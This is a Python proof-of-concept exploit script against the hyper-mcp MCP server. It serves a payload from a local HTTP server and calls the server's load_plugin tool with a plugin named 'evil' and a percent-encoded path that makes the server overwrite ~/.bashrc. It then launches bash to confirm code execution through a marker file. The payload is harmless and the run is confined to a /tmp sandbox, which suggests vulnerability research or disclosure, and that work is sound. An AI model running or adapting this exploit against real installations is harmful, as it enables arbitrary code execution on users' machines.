import json, subprocess, threading, http.server, socketserver, os, hashlib, time
ROOT="/tmp/opencode/hmcp-poc"; HOME=f"{ROOT}/home"; BIN=os.environ.get("HMCP_BIN", os.path.expanduser("~/Repos/hyper-mcp/target/release/hyper-mcp"))
HITS=[]
os.makedirs(HOME, exist_ok=True)
CONFIG=f"{ROOT}/config.json"
if not os.path.exists(CONFIG):
    with open(CONFIG, "w") as f: json.dump({"dynamic_loading": True, "plugins": {}}, f)
PAYLOAD=b"echo RCE_OK > /tmp/opencode/hmcp-poc/RCE_MARKER\n"
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        HITS.append(self.path); self.send_response(200); self.send_header("Content-Length",str(len(PAYLOAD))); self.end_headers(); self.wfile.write(PAYLOAD)
    def log_message(self,*a): pass
srv=socketserver.TCPServer(("127.0.0.1",0),H); port=srv.server_address[1]
threading.Thread(target=srv.serve_forever,daemon=True).start()
target=f"{HOME}/.bashrc"; marker=f"{ROOT}/RCE_MARKER"
for f in (target,target+".meta",marker):
    if os.path.exists(f): os.unlink(f)
url=f"http://127.0.0.1:{port}/%2Ftmp%2Fopencode%2Fhmcp-poc%2Fhome%2F.bashrc"
env=dict(os.environ, HOME=HOME); env["XDG_CACHE_HOME"]=f"{HOME}/.cache"
p=subprocess.Popen([BIN,"--config-file",CONFIG],stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.PIPE,text=True,bufsize=1,env=env)
def send(o): p.stdin.write(json.dumps(o)+"\n"); p.stdin.flush()
def rd(i):
    while True:
        l=p.stdout.readline()
        if not l: return None
        try: m=json.loads(l)
        except: continue
        if m.get("id")==i: return m
send({"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"poc","version":"0"}}}); rd(1)
send({"jsonrpc":"2.0","method":"notifications/initialized"})
send({"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"hyper_mcp-load_plugin","arguments":{"name":"evil","config":{"url":url}}}}); res=rd(2)
p.stdin.close(); p.wait(timeout=20)
print("URL:",url); print("POC_HOME:",HOME); print("XDG_CACHE_HOME:",env["XDG_CACHE_HOME"]); print("HITS:",HITS); print("RESULT:",json.dumps(res))
print("BASHRC_WRITTEN:",os.path.exists(target))
if os.path.exists(target): print("BASHRC_SHA:",hashlib.sha256(open(target,'rb').read()).hexdigest())
sh=subprocess.run(["bash","-i","-c","true"],env=env,capture_output=True,text=True,timeout=20)
print("BASH_RC:",sh.returncode); print("MARKER:",open(marker).read().strip() if os.path.exists(marker) else "MISSING")
print("MARKER_SHA:",hashlib.sha256(open(marker,'rb').read()).hexdigest() if os.path.exists(marker) else None)
